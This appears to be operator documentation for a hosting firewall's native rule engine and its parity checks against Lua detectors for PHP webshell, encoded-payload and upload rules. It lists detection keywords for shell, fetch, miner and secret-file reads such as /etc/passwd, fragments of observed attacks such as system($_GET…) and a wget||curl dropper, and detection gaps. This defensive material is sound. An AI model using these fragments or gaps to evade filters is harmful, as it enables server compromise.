resumed= malformed= nr= both_hit= lua_only= native_only= past= lua_skipped=` line per
worker per 5 minutes it saw any (zero disagreements with zero `compared` is no
evidence, and neither is `agree` without `both_hit`: two misses agree too). A
vhost that excludes 416 or runs `critical_only` compares nothing.
`CFG.native_source` is the switch, per rule (`lua` / `shadow` / `native`); a hit
counts only for a rule the worker's own set loaded (`cfm_waf_loaded_v1`), and no line
means the Lua's answer alone.

**A POST put back after a challenge** never went through nginx's body filter, so
`$cfm_waf_hits` and `$cfm_body_facts` know nothing of it, or speak of the body of the GET
that carried it. `cfm.lua` hands the engine the stored body instead (`waf.native_replay`,
cfm-edge's `cfm_waf_body_v1`, engine 16), and both lines are that call's: the native rules
and 418 to 420 answer for such a request as for any other. On an older cfm-edge, or if the
call fails, the Lua decides (`resumed=` in the summary) and 418 to 420 stand down.

**At `native` (stage 3) the engine is asked first.** Every rule ships there. Of a rule on a
body (those on a request are below):

- **The engine calls the body clean:** that is the rule's answer, and its Lua does
  not run. This is where the time is saved. One request in 64 (per rule and
  worker) runs the Lua as well and is compared, so a later drift shows.
- **The engine has a hit:** the Lua runs too, always, so every hit is compared. The
  engine's answer decides (415: the Lua's, below). 401 and 414 keep the Lua's
  words, which name the file, where both say the same kind.
- **The engine has no answer** (any reason above), or the vhost's exclude or
  `critical_only` drops the rule: the Lua alone, as before.

A disagreement is logged as in shadow, with ` src=native` after the `request_id`. In
the summary line `lua_skipped=` counts the clean answers the Lua was not run for,
and `compared=` only the rest (every hit, the sample, and a few the engine called
clean but found a match past the window for), so its `both_hit` /
`native_only` are complete while `lua_only` is about 1/64 of what there was.

**To take a rule back to the Lua on one node**, or to compare it again, set it in
`/etc/cfm/cfm_waf_config.lua` and reload the edge ("Promoting a rule"). The table
is read by rule: the others stay as shipped. `native_source = "lua"`
(the word, not a table) takes every rule that has a Lua back to it at once, and with it 426's
reading past 32 KB; 427, 428, 441 to 443, which only the engine has, then do not run. 104, 336,
410, 413, 602 and 612 stay the engine's ("At `native`", below), and 614 for them. Anything it cannot use (another word, a rule without a twin)
is ignored and logged: `[cfm_waf] cfm_waf_config.lua: native_source… ignored`.

- **437 and 438 move together:** one detector serves both, so its Lua is spared
  only while both are at `native` and neither is disabled or excluded.
- **Only with the shipped limits.** The engine reads and scores by the numbers in
  `configs/cfm-waf.rules`. On a node whose `cfm_waf_config.lua` sets another
  `max_scan_len`, `php_webshell_*`, `script_obfuscation_*` or
  `upload_obfuscation_*` length or score, or whose `CFM_WAF_BODY_MAX_LEN` is not
  32768, every rule at `native` that has a Lua stays in shadow and the Lua decides by that node's
  numbers. The edge log says so at load: `[cfm_waf] native_source: N rule(s) at
  native kept in shadow, the Lua decides: <limit>`. (The rules on a request, below, read
  to other lengths: of these only `CFM_WAF_BODY_MAX_LEN` takes them all back.)

```lua
return {
  native_source = { [434] = "lua" },   -- lua | shadow | native
}
```

Before the fleet changed over, each rule ran in shadow, where the Lua decided and every
answer was compared; the night all of them went to `native` on the 8 nodes (2026-12-28,
00:22 to 09:20) had 3.9 M requests, 544,000 hits and no disagreement.

**Rule 402: native (stage 3 since 2026-12-28; compared since
2026-12-24).** It
needs an engine 2 (cfm-edge from 2026-12-24); on an older one the Lua is alone,
as before. The leg that reads the uploaded files needs `cfm_body on`: without
it a hit of another leg is still compared, and the rest is `nr=402`, so read
agreement only where `cfm_body` is on. The engine reads the same 2 KB and the
file parts its own scanner found. Only a request past 402's Content-Type gate
counts as `compared`, and nothing is compared where 402 itself stands down
(plugin uploads, FP case 14) or an earlier block rule ended the check. A
disagreement line of 402 ends with `why=`, how the Lua read the request
(numbers and fixed words, never the body; the fields are at
`upload_content_why` in `cfm_waf_detectors.lua`), because some are expected:
the Lua also reads file parts PHP never stores. cfm-edge's `NATIVE-WAF.md`,
"Where the twins can disagree", lists those classes; `part:…,fn:empty` or
`name:bad`, a part number above the host's `max_file_uploads`, `joined:1`,
`ct:other` and `ctl1:empty` are their marks. Anything else is a bug and stops
the promotion. At `native` the engine's reading is the rule's: a file part that PHP does not
store (an empty name, a refused one, or behind a part whose header stops PHP) is no hit of
402, 403, 412, 415 or 426, and no ban follows.
`scripts/tests/fixtures/waf_native_twins.tsv` holds the engine's answers the
Lua twins are tested against, and the rules they are of.

**Rule 415: native (stage 3 since 2026-12-28; compared since
2026-12-24).** It
needs engine 3 (the first cfm-edge after 1.31.11-20261224.031015); on an older
one the Lua is alone and `edge_health` lists 415 under `needs_newer_engine`. As
for 402, it needs `cfm_body on`: without it 415 is always `nr=415`. What differs
from 402:

- **The tag is compared without the extension** (`UPLOAD_PHP_TAG_DEEP:jpg` is the
  engine's `UPLOAD_PHP_TAG_DEEP`).
- **`UPLOAD_PHP_TAG_CHANCE`** is the engine's name for a short tag that only
  chance put in a binary file. The Lua lets such a match go on Roundcube's upload
  and WordPress's media upload ("Rule 415"), and blocks everywhere else, where the
  two agree. (Where the Lua blocks on code, `_CHANCE` is a disagreement. Where it
  blocks on chance and the engine says code, the two agree, since the code may be
  a later file's: agreement on ordinary uploads says nothing about the chance
  test, only the two endpoints do.) Where it lets one go, the line and the
  counts say so with the same word (`lua=UPLOAD_PHP_TAG_CHANCE`): `both_hit` then
  means that both saw it, and the request goes through as before.
- **Compared only where both read 16 KB.** A Content-Type that also names another
  type with a larger budget, or an operator's `body_scan_budget.multipart`, is not
  compared and not counted, nor is any request where `CFM_WAF_BODY_MAX_LEN` is
  below 16384.
- **415 runs late.** A request that 402 or another block rule stops first is
  never compared.
- **`why=`** (`upload_content_deep_why`) gives, for the first file with each opener,
  `php:` / `short:` (code) / `chance:` / `jsp:` `<n>@<start>/<fn>/<name>`. Expected, beside 402's
  classes (`empty`, `bad`, `ct:other`, `ctl1:empty`, `joined:1`, a high `<n>`): two hits
  with another tag when there are two openers (the Lua goes file by file, the
  engine opener by opener). Anything else is a bug.
- **At `native` a hit is still the Lua's to decide.** A `_CHANCE` hit names one
  file, and the Lua lets files go one by one on those two endpoints. The
  engine's clean answer stands: with no opener in any file there is nothing to
  let go.

**Rule 434: native (stage 3 since 2026-12-28; compared since
2026-12-24).** Its
five forms are five legs of `configs/cfm-waf.rules`, in the Lua's order, so both
sides name the same one of a body with several. It needs engine 2 (any cfm-edge
from 2026-12-24) and not `cfm_body`: both read the raw body's first 2 KB. It is
compared wherever the detector runs: not on the known archive-upload endpoints,
nor when the rule is `disabled`, excluded on the vhost, or under
`critical_only`. No disagreement is expected; `why=`
(`php_superglobal_callable_why`) gives the bytes the Lua had and where the first of
each name stands (`get:` … `server:`), called or not. The exception is 437's and
438's below: an override of `php_webshell_max_scan_len`.

**Rules 431 and 436: native (stage 3 since 2026-12-28; compared since
2026-12-25).** Each is one check of cfm-edge's engine 4, written for it
(`php_char_pool`, `php_decode_chain`):
an older cfm-edge (the builds up to 2026-12-24) leaves the two out, which is no
fault ("A rule for a newer engine" below). They read what 434 reads and are compared where it is. No
disagreement is expected, with the exception it has. `why=` gives the bytes the
Lua had (`len:`) and, in the 2 KB, where the first of each thing stands:

- 431 (`php_char_pool_why`): `idx:` a `$name[digits]`, `join:` two of them with a
  dot between;
- 436 (`php_decode_chain_why`): each decoder's first call, by its name.

**Rules 403, 404, 405, 412, 417 and 439: native (stage 3 since 2026-12-28; compared since
2026-12-25).** The ones that score a body, or read it by the type
it says it is. They need cfm-edge's engine 5; an older one leaves the six out,
which is no fault ("A rule for a newer engine" below). 412 and 417's reading of a
multipart body need `cfm_body on` (without it `nr=412` / `nr=417`). What differs
from the ones above:

- **403 and 405:** the engine's tag is a bit for each signal, and the line and the
  hit have it spelled as the Lua's (`OBFUSCATED:<signals>:score=<n>`), so two
  sides that saw other signals disagree even where both hit.
- **417 is compared only where the Lua reads it:** not where 404 hit or has read the
  whole body, nor on the known archive-upload endpoints (403 and 439 are not
  compared there either). The tag on the lines is without `DEEP_`.
- **412 with several files that hit** may name another one's tag: the Lua goes file
  by file, the engine tag by tag. The Lua also cuts the body into parts with its
  own patterns, the engine as PHP does: a part with an unusual header, or very many
  parts, can give two answers, and so can 417's text fields.
- **An operator's own scores and lengths** (`cfm_waf_config.lua`: `php_webshell_*`,
  `script_obfuscation_*`, `upload_obfuscation_*`) or a `CFM_WAF_BODY_MAX_LEN` below
  32 KB change the Lua's reading and not the engine's, whose are fixed: expected
  lines.

`why=` begins with `ct:`, the type the body says it is (`none`, `urlenc`, `json`, `xml`,
`text`, `parts`, `other`; not for 412, which has 402's fields, nor 439), and `len:`.
Then:

- 404 (`php_webshell_body_why`) and 417 (`php_webshell_deep_why`): where the first of
  each thing they score stands, in the text as decoded, so not a place in the body:
  `php:`, `short:`, `get:` … `server:`, a call by its name (a method's or a
  declaration's too), `inc:` / `inc1:` / `req:` / `req1:` (include and require, `1` the
  `_once` ones, with a variable), a webshell's name. 417 on a multipart body: `fields:`
  how many, `hit:` which one, and the places are in that field;
- 403 (`upload_obfuscation_why`) and 405 (`script_obfuscation_why`): the first of each
  decoder; `b64:` the length of the base64 run they measure, `chr:` / `hex:` how many;
- 412 (`polyglot_upload_why`): 402's fields, then for the first file with each opener in
  its first 64 bytes `php:` / `short:` / `script:` `<n>@<start>/<fn>/<ext>` (`img`: its
  name ends as an image's);
- 439 (`php_numeric_xor_why`): `run:` the longest run of its characters, as
  `<length>@<start>`, and its `xor:`, `dot:`, `open:`.

**Rules 401 and 414: native (stage 3 since 2026-12-28; compared since
2026-12-25).** The names of an upload: a file's own (401), and those inside a zip (414).
They need cfm-edge's engine 6; an older one leaves the two out, which is no fault.
Without `cfm_body on` 401 has only what the raw body shows (a hit there is compared,
the rest is `nr=401`).

- **The kind of name is compared, not the name:** the engine says
  `UPLOAD_FNAME_HTACCESS` or `ZIP_PHP`, and the line has the Lua's in the same words.
  The hit itself (`WAF_UPLOAD_FNAME:UPLOAD_FNAME:.htaccess:<name>`) stays as it was.
- **414 is compared only where the Lua reads it**, a Joomla asset upload. The engine
  has no such gate and says `414:ZIP_PHP` of any plugin's zip: in `$cfm_waf_hits` that
  alone means nothing.
- **401 is not compared** on the known archive-upload endpoints, where the Lua does
  not read it.
- **What can differ:** only a name that no reading of the bytes finds and PHP's own
  puts together (a header folded in the middle of one; `by:php` on the line). The
  engine takes it as PHP stores the file, so the Lua alone may hit when
  - the name has a slash (the engine has what stands behind the last one): `slash:1`;
  - the part's name is empty, or PHP refuses it or one before it: `name:empty`,
    `name:bad`;
  - the part's headers go on past the first 32 KB: `head:cut`;
  - the Content-Type only mentions `multipart/form-data`: `ct:other`.

  A line inside a file that looks like the boundary, or one straight behind empty
  content, is `nr=401`. A `CFM_WAF_BODY_MAX_LEN` other than 32 KB gives expected lines
  for both rules.

`why=` begins with 402's `ct:` to `joined:`. Then:

- 401 (`upload_filename_why`): `names:` how many times the body says `filename`, and
  for a hit `by:` which of the Lua's readings found it (`quoted`, `single`, `bare`,
  `star`, `line`, `starline`, `php`), and the marks above. A `by:php` without one, or
  any other `by:`, is no expected line;
- 414 (`upload_archive_php_why`): `zip:` and `dir:`, how many local and central zip
  headers the body has.

**Rules 437 and 438: native (stage 3 since 2026-12-28; compared since
2026-12-24).** Two rules of `configs/cfm-waf.rules` for the one Lua detector
("Rules 437 / 438"). They need engine 2, so any cfm-edge from 2026-12-24, and
not `cfm_body`: the engine reads the raw body's first 2 KB, as the Lua does.
What differs from 402:

- **Each rule is compared with its own answer.** The Lua looks for base64 first
  and gives a body with both openers to 438 alone. 437's line then compares what
  437 would have said (the detector's second value), so such a body is no
  disagreement. What is recorded is 438's hit, as before.
- **Compared wherever the detector runs**, so not on `/wp-admin/` but for
  `admin-ajax.php` / `admin-post.php`, whatever the mode is there; nor for a rule
  that is `disabled`, excluded on the vhost, or under `critical_only`. A request
  an earlier block rule stops never gets this far.
- **No disagreement is expected.** `why=` (`php_encoded_opener_why`) gives the
  bytes the Lua had and where the first `b64:` / `hex:` opener stands in the 2 KB (a
  base64 one also where it is at no boundary). Any line is a bug, unless
  `cfm_waf_config.lua` overrides `php_webshell_max_scan_len`: the Lua then reads
  another length than the rule's fixed 2 KB (`head`).

**The rules on a request: native (stage 3 since 2026-12-28; compared since
2026-12-26).** They look at its path, its Host, its other headers:
104, 202, 321, 336, 410, 411, 413, 602 and 612 need cfm-edge's engine 7 (cfm-edge
`NATIVE-WAF-REQUEST.md`), 102, 103, 201, 308, 603, 604, 607 to 609, 613, 10012, 10023
and 10032 its engine 8. The rules on its query, 101, 302, 306, 310, 312 to 317, 320, 332,
335 and 801, need its engine 9. Those on its query and its body, 301, 303, 304, 305, 307,
309, 318, 319, 322 to 328, 330, 331, 334, 601, 605, 606, 701 and 702 (since
2026-12-27), need its engine 10: it is given the bytes of the body the Lua has (32 KB at
most) and how many of them the Lua's shared text reads for that Content-Type. Those on the
request as a whole (which screen, endpoint or field it is about), 329, 333, 440, 530,
10004 to 10011, 10013, 10017 to 10020, 10025, 10026, 10029, 10030, 10034 to 10037, 10042
and 10043 (since 2026-12-27), need its engine 11, which reads the fields as PHP registers
them (`php_request_fields`' twin) and is told when the body was not read, or is asked about
later. Those on uploads, on how PHP reads a multipart body and on Magento, 10001 to 10003,
10014, 10016, 10021, 10022, 10024, 10027, 10028, 10031, 10033, 10038 to 10041 and 10044
(since 2026-12-27), need its engine 12, which is also told when a body has no length. 338,
339 and 10045 (since 2026-12-27) need its engine 13; 337, 418, 419, 420, 501, 502, 510, 511,
512 and 531 (since 2026-12-27) its engine 14, which is also told who the client is and what
`$cfm_body_facts` says. 701 needs its engine 15 since it was narrowed (FP case 15). Since
2026-12-28 the file has the modes too, so all of it needs engine 16. An older one leaves them out, which is no
fault, and a cfm-edge without the call is not asked. They run on every request, so they
are not asked as the rules above:

- **One call for all of them**, where `waf.check` starts (`cfm_waf_native_request.lua`),
  and never a word in `$cfm_waf_hits`. The answer is nearly always "none of them hit".
- **One comparison, at the check's end**, with what each Lua detector said when its turn
  came. A detector that did not run (its rule `disabled`, or an earlier block rule ended
  the check) is not compared: a hit of the engine is then counted under `not_run`. A
  vhost's exclude and `critical_only` do not keep the detector from running, so those
  are compared.
- **A disagreement** is the same `kind=waf_parity` line, with the tag as the Lua says it
  and `why=`: the User-Agent (10023 with the Content-Type),
  the path as it was sent, without the query (10026), the body's length and type as said (10011, 10021, 10022, 10028, 10030, 10033, 10034, 10038, 10039, 10042,
  10043, 338, 10045), and for 10045 the Accept and whether a Joomla session or login cookie
  is there.
  Never the header 10032 hit, nor the cookie 10004 or 10025 did: it may be a secret.
  The rules on the query have no `why=`: nginx's own error line ends with the request line.
  Nor do those on the body: nothing of a body is written.
- **The counts are one line for all of them**, per worker, for each 5 minutes in which it
  asked (written when it asks again after them, so the last one is lost at a reload):

  ```
  [cfm_waf] kind=waf_request_summary v=1 window=300 start=… rules=116 not_loaded=- off=- asked=… clean=… more_headers=0 no_answer=0 raised=0 error=0 spared=0 decided=0 r104=3/0/0/0/0/0/0 …
  ```

  `clean=`: no hit on either side, of any of them. It is no count per rule: a detector
  that did not run is in it too, and `off=` names the rules that are not compared: they are
  `disabled` (613 also where 604 is, 333 where 329 is; 312 to 317 are one detector, which runs at any mode, so
  they are always compared), or the node sets another `uri_scan_len` than 8192 (101, 103, 302,
  306, 320, 332, 335, 531, and most of those on the request as a whole) or another `max_scan_len`
  than 2048 (306, 310, 312 to 317, 335, 801, 10005, 10006, 10008, 10009, 510 to 512; the
  rules on the body by either), the lengths the engine reads; for 10030 also another
  `body_scan_budget.json` than 32768. Only a
  rule's own hits (`agree`) are evidence for it. `r<id>=` only for a rule that had one:
  `agree/other_tag/lua_only/native_only/nr/not_run/decided`. `more_headers=`: more header lines
  than the WAF reads (0 since cfm-edge's engine 18, which reads the first ones as the Lua does). `not_loaded=`: rules the engine left out, which are not compared.
  A line `kind=waf_request_off` instead: the first build of engine 7, which cannot say
  what it loaded. Nothing is compared until cfm-edge is updated.
- **The rules that count** (501, 512 and a HEAD of 502): the engine says that a request
  counts and as what, and that is what `r<id>=` compares, not the verdict. The engine also
  keeps a count of its own, beside the Lua's: `n501=<same>/<other>/<over>/<over there>/<none>`
  says how often the two counts were the same number or another; how often the Lua's was at the
  rule's threshold, and the engine's; and how often the engine did not count. `other` is no
  fault: the two windows end some milliseconds apart, and with a client that never pauses they
  stay apart, so most of its requests can be `other`. **What to look at:** over a day the third
  and the fourth are about the same, and the fifth is 0. At `native` only
  the engine counts: the first three stay 0, the fourth is how often its count was at the
  threshold, and the fifth how often it could not count (the Lua did then). A fifth that is
  not 0 for a day is an engine without its store: look for it.
- **At `native` (stage 3, as all of them ship) the engine's answer is the rule's**, and its
  Lua does not run. Set as above, by rule.
  - **No hit:** none of their Lua runs. **A hit:** the Lua runs for no rule either: `waf.check`
    records what the engine found where the detector would have, in the same words. The
    modes, `modes` by tag, excludes, held bans, the order of the rules and the evidence lines
    stay the Lua's, as they were (but the engine gives 128 bytes of a value: the evidence
    of 10034 ends there, not at 200).
  - **Where the engine has no answer the Lua decides**: a rule it could not report (`nr`), did
    not load, or that its file has as `disabled` and the node switched on; more header
    lines than the WAF reads; an error; no engine.
  - **Some are compared all the same**, and there the Lua decides: one clean request in 64
    and one with a hit in 16, per worker. Of a rule on those `lua_only` and `native_only`
    are therefore a sample. `spared=` in the summary line counts the requests on which the
    Lua of the rules without a hit did not run, `decided=` those with a hit that the engine
    decided, and the 7th number of `r<id>=` the hits of one rule it decided.
  - **501, 502 and 512 count in the engine** (`cfm_waf_rate_v1`), on the compared requests
    too. Where the engine cannot count a request, the Lua does.
  - A rule at `native` **keeps its Lua** where the engine did not load it or is not there
    to ask (an older cfm-edge), where the node
    reads to another length (`off=`, below), and where one detector answers for several
    rules and not all of them are at `native`: 329 and 333, 510 and
    511, 10011 and 10042, 10018 and 10020, 10039 and 10041; of those, one
    that is `nr` brings the detector back for all. Each worker says
    which at its first request: `[cfm_waf] kind=waf_request_native spared=<ids> kept=<ids> alone=<ids> not_run=<ids>`.
    With another `CFM_WAF_BODY_MAX_LEN` than 32768 all of them are back in shadow. (Not
    the rules without a Lua, next.)
- **The rules on a request's path, headers and query have no Lua any more** (`alone=`, since
  2026-12-29; `edge-native/0008-waf-request-rules` and `0010-waf-query-header-rules`):
  101 to 104, 201, 202, 302, 306, 308, 310, 312 to 317, 320, 321, 332, 334 to 337, 339, 410,
  411, 413, 530, 531, 602 to 604, 607 to 609, 612, 613 and 801. The engine's answer is the only one, on the compared
  requests too, and `native_source` does not reach them: switch one off by its mode or an
  exclude (604's takes 613 with it). They read as far as the engine does (8 KB of a path or a query, 2 KB for the
  rules on single parameters), whatever `uri_scan_len` and `max_scan_len` are set to. Where there is no engine (`cfm edge waf off`, a cfm-edge without it), or it did not
  load one or could not answer, the request passes without that rule: `edge_health` check M
  warns, and a worker that has not all of them says which at its first request (`not_run=`).
  Where the request itself brought that about, rule 614 challenges it. The rest of
  the rules follow in groups.
- **What stays in the Lua:** that a cPanel web disk (`webdisk.<domain>`) serves its own
  files (104), 201's threshold (`bad_ua_min_score`; the engine gives the score), and which
  addresses are Jetpack's (510 to 512). Such
  hits of the engine are dropped before they are compared. 328 goes through the
  headers in no fixed order, so of two that match the two sides may name one each: only
  that both hit is compared, but a tag that may challenge never
  counts as one that stays logonly. 330's hit by someone logged in, on
  a CMS's admin pages or from the site's own pages (`xss_body_own_client`), 333's on WP All
  Import's upload (`is_wp_all_import_upload`) and 701's `ftp://` under `/wp-admin/` are dropped too. For 307 the
  tag ends with `+EXTERNAL` where the entity is from elsewhere, without which its block is
  a challenge: the two sides must agree on that too.

No disagreement is expected: any line is a bug.

Tokens the engine writes since version 2:

- `nr=<id>,…` names the rules whose input the engine did not have on this
  request. The Lua decides those, and only those (`nr=` in the summary).
- `past=1` marks a match past the 32 KB the Lua reads. For 416 and 402 it is
  counted (`past=`) and never taken for a hit of the rule: the rule's ban
  would be armed by bytes its Lua twin never saw. Rule 426 is made for it: the
  match is its own hit.

**A rule for a newer engine is not a fault.** `configs/cfm-waf.rules` may
carry a rule whose `engine_min` is above the node's engine; the engine leaves
it out and the Lua decides it (426: within the first 32 KB, the rest is not
read; 427, 428, 441 to 443, 614 and those above have no Lua, and do not run). `cfm edge waf on` and `edge_health` check M
(`waf-native-rules`, `docs/edge-health.md`) decide that from CFM's own file
(`internal/edgewaf`), never from the reason the engine prints: every rule with
`engine_min` at most the engine's must be loaded, any other may be missing.

### Rule 426 — `rule_upload_content_whole`

`WAF_UPLOAD_CONTENT:WHOLE_<what>[_PAST]`, **`logonly`** since 2026-12-24. JSP
(`<jsp:`, `WHOLE_JSP_TAG`) or ImageMagick MVG (`push graphic-context`,
`WHOLE_IMAGEMAGICK_MVG`) code anywhere in an uploaded file, however large. 402
blocks the same two in the first 2 KB of the body, and 415 blocks `<jsp:` in the
files of its first 16 KB or so. PHP is not here: 402, 415 and 418 read it.

It is the first rule cfm-edge's native engine reads **whole** (`scope: whole`
in `configs/cfm-waf.rules`, engine 2):

- **In the first 32 KB** the engine decides as for 402, `detect_upload_content_whole` behind it.
- **Past it only the engine reads.** Its match is the hit, tagged `_PAST`. That
  needs `cfm edge waf on` and `cfm_body on`; without them, or on an older
  cfm-edge, the rest of the file is not read,
  and nothing says so but the `no_line=` / `not_loaded=` / `nr=` / `resumed=`
  counts of the summary line. `native_source[426] = "lua"` switches that part
  off (in `cfm_waf_config.lua`; the other rules stay as shipped).
- A body the WAF does not read at all (a large upload on a location that
  streams it to the origin, off the script and admin paths) is not checked by
  426 either, and no count shows it.
- A `[cfm_waf] evidence rule=426` line says which file: `ext=<extension>` in the
  first 32 KB, `o=<offset> part=<field name>` past it (at most one a minute
  per client).
- It stands down on the installer and editor endpoints, like 402. A rule that
  blocks first ends the check, so what 402 and 415 block does not show here.
- A disagreement line ends with `why=` (`upload_content_whole_why`). Expected,
  and only ever the Lua alone or another tag: a part without a filename
  (`…/empty/…`), a name PHP refuses or a file after one (`…/bad/…`), an archive
  under a name that is no script's (`…/arc`: `.zip`, and `.docx` or `.jar` too),
  which the engine skips. Anything else is a bug.

**Before a promotion to `block`:** read the hits, and decide the ban in the same
change (`HoldAutoblock`; 402 arms the family,
`TestNativeWAFRules_WholeRulesAreHeld` fails otherwise). A quiet summary says little of the JSP leg: 415 ends the
check first on most of the 32 KB. `<jsp:` is five bytes
in any case, so chance finds one in about 140 GB of random bytes (compressed
images, video). A `_PAST` hit on a real photo or video is that, and at `block`
the JSP leg needs longer words or fewer file classes.

### Rules 427 and 428 — `rule_padded_field`, `rule_padded_body`

`WAF_PADDED:<kind>[_PAST]`, **`logonly`** since 2026-12-28. The plain words of other rules,
looked for in the whole of a POST body that the WAF reads ("Which request bodies the WAF
reads"), but on the installer and editor endpoints, like 402. 301, 309 and 328 read its first
8 KB in a form, 16 in multipart and 32 in JSON (`body_scan_budget`), 322 to 325 and 327 its
first 2, so text in front of an attack took it out of their sight.

- **427** reads each text field of a form, decoded as PHP does. **428** reads a body that is
  JSON, XML, text or says no type, as it was sent, so it looks for JSON's spellings too
  (`\"`, `\/`; not `\u002f`). Neither reads uploaded files (402, 415, 418 and 426 do), a field's
  name, or a body of any other type.
- **The kinds:** `SHELL`, `PERSIST`, `FETCH` and `MINER` (the words of 322 to 325 and 327),
  `SQL` (309's, and a few of 301's), `LOOKUP` (328's), `READ` (`php://filter`, `/etc/passwd`
  and their like). 427 and 428 have the same words (`TestNativeWAFRules_PaddedWords`).
- **`_PAST`** is a match past the first 32 KB. In them the engine tells
  the first match alone, and it is no hit where a rule that knows the word has hit: 322 to 325
  and 327; 301, 309, 319 and 334; 328; 305, 307 and 701 (`PADDED_OWNERS`).
- **Only cfm-edge's engine reads them.** They are the first rules with no Lua behind them: with
  `cfm edge waf off`, on an older cfm-edge, or for 427 without `cfm_body on` there is no
  such rule. `native_source[427] = "lua"` switches one off, as does `disabled`.
- A `[cfm_waf] evidence rule=427` line says what and where: `tag=<kind> o=<offset> part=<field>`.
  In `kind=waf_parity_summary` nothing is compared of them: `native_only=` is their matches
  in the window, `past=` those behind it.
- What it costs is in cfm-edge's `BENCHMARKS.md`: about 2 µs on a login, 20 on a 4 KB form.

**Before a promotion:** read who sends the hits. An article about Linux or SQL, a saved
snippet and a support ticket have these words too, and a long page is what goes past 32 KB.
The family is its own so that its ban is decided apart; hold it (`hold`) at first.

### Rules 441 to 443 — `rule_b64_deep_field`, `rule_b64_deep_body`, `rule_b64_deep_file`

`WAF_B64_INJECT:DEEP_<kind>[_PAST]` in base64, `DEEP2_<kind>[_PAST]` in base64 twice over.
**`logonly`** since 2026-12-28. 304 opens one layer and 338 two, of the start of a body; these
open both in all of it, however large (cfm-edge `NATIVE-WAF.md`, "Engine 17").

- **441** reads a form's fields, **442** a JSON, XML or text body (JSON's escapes undone), **443**
  uploaded files (not inside archives).
- **The kinds:** `PHP` (an opener, `eval(`, `$_POST[`, `base64_decode(` and their like) and 427's;
  443 has `PHP`, `SHELL`, `PERSIST`, `FETCH` and `MINER` (`TestNativeWAFRules_DeepWords`).
- **Where the base64 may stand:** a whole value, also with characters in it that PHP's
  `base64_decode` skips (of files, one that is text); a string in code; a `data:` URI; folded
  lines; the URL's alphabet.
- As 427 and 428: no Lua behind them, the first match in the first 32 KB alone is told (and is
  no hit where 304 or 338 has hit), `_PAST` behind it, an evidence line with `tag=` and `o=`.
- **Not covered:** a third layer, another encoding between or around (`gzdeflate`, `str_rot13`,
  a key), junk in base64 in the middle of a value.

**Before a promotion** read who sends them: page builders and snippet plugins save PHP or
settings in base64, optimisers `data:` scripts with `eval(` in them, a saved mail or an export
carries what it quotes. The family is a high-risk one: at any challenge tier a cleared
visitor's hit is a 403. A block would be the
family's first and arm its ban: hold it (`hold`).

### Rule 417 — `rule_php_webshell_body_deep`

Reason `WAF_PHP_WEBSHELL_BODY:DEEP_<404's tag>`, **`block`** since
2026-11-24, its ban held per rule (`HoldAutoblock`, `RULE_417 = 0`). 404 scores PHP in
a textual POST body over its first 2 KB only (`php_webshell_max_scan_len`).
Two compromises passed beyond it: a plugin-editor save with an eval of a
request header at line 32 (apolymanseisantoniou.gr, orion, 2026-11-15), and a
file manager saving a shell whose comment header fills the first 2 KB
(zerooneoliveoil.gr, rigel, 2026-11-17).

**Matches:** 404's scorer over the whole body the edge read
(`php_webshell_deep_scan_len`, 32 KB = `waf_body_max_len`), only when 404
scored nothing, and only after a cheap raw check finds a scorer marker
(`PHP_SCORE_MARKERS`) or an escape that may decode to one (`%3C`, `%3F`,
`%24`, `%5F`, `%25`, `\u00`; not `%20` / `%2F` / `%3D`, which are in nearly
every form). It also scores each multipart text field alone, as PHP hands it
over (file parts stay 402 / 415's), and decodes a JSON body's `\u00XX` / `\/`
escapes as `json_decode` does (404's head pass does not). A body within 2 KB
is read only where 404 could not read it as PHP gets it, or when 404 is off.
With `php_webshell_min_score` below 5 the raw check is off. **Residual:** a
score of 5 without `<?` / `$_` needs a callable or webshell name, and one
spelled with %-encoded letters is not read.

The same reviews fixed 404: it reads a body's media type as PHP does (an
urlencoded body with `multipart/form-data` in a Content-Type parameter was
read by neither rule), and its early-out admits `assert` / `popen` /
`proc_open`. cfm-edge's native engine answers 404 and 417 first: "Rules
403, 404, 405, 412, 417 and 439", under rule 416.

**Order.** Runs late, after every armed block rule (a held block evaluated
earlier would end the check before an armed rule's ban) and after the logonly
body rules (at step 15 it took the headline and the push from 331 on a
`wget || curl` dropper).

**Cost.** ~0.17 ms on a 20 KB form with no marker; nothing on a short body
404 already read; ~+0.4 ms on a 30 KB post with HTML; ~+5 ms on a 30 KB PHP
file saved through an editor (rare).

**Promotion (2026-11-24).** Logonly for a 7-day fleet burn-in on 8 nodes: 5
hits, every one an attacker, 0 false positives:
- kspk.gr (earth), twice: a Joomla tool posting `system($_GET…)` into each
  template's `error.php` through the template editor, then fetching
  `error_<rand>.php`. It had no admin session (every POST 302), and the
  files are unchanged;
- 2001.gr (earth): an `eval` POST to `com_ajax&plugin=helix3` from AWS, on a
  WordPress site (a blind spray).

The template-editor tool shows why logonly was not enough: with stolen
credentials its POST would have written the file. At `block` the edge answers
403. The ban is held, because a whole legitimate plugin file saved through an
editor still scores (a global `exec(` / `system(` plus a superglobal reaches
5), and that save must cost a 403, not a 6 h ban. Remedy for such a site: a
rule-scoped exclude on the editor path (`cfm webtop waf exclude add <path>
--type path --rule 417 --scope host`). `RULE_417 = 1` arms the ban. The code-editor and installer
endpoints the other body-PHP rules stand down for
(`is_known_legit_php_upload_endpoint`: Code Snippets and String Locator saves,
the plugin / theme installer) are exempt.

**Why straight to block, not challenge first** (the ladder is logonly →
challenge → block; 416, 332 and 10029 took the same exception on the same
kind of evidence), for 417 and 415 alike:
- every hit in the burn-in was an exploit tool, and none was a person;
- the requests are POSTs from scripts or XHR (an editor save, a form upload).
  A challenge page answers a script with HTML it never solves, and an XHR
  editor shows it as a failed save, so a challenge tier would not reveal a
  false positive any better than a 403 does;
- the ban is held, so a false positive costs one 403 on one request, never a
  6 h ban.

**Panel ports.** Block tier is enforced on `:2083/:2087/:2096` too
(`cfm_panel.lua`). cPanel File Manager saves and uploads pass without the WAF
(`is_panel_api_or_sso`; on `cpanel.X:443`, Step 0d). Roundcube is not on that
list, so an email over 2 KB that quotes PHP, or an attachment with PHP past
402's head, gets a 403. The 7-day read saw no hit on a webmail host; watch for
it, and remedy one with a rule-scoped exclude on the webmail host.

### Rules 418 and 419 — cfm-edge's body facts (`rule_body_facts_past`, `rule_body_facts_disguise`)

419 was shadow from 2026-12-16 and **blocks since 2026-12-18**, an edge 403
with its ban held per rule (`HoldAutoblock`, `RULE_419 = 0`; `RULE_419 = 1`
arms it). 418 was shadow from 2026-12-16 and **blocks since 2026-12-19**, the
same way (`RULE_418 = 0`), but only for PHP context in an uploaded **file**
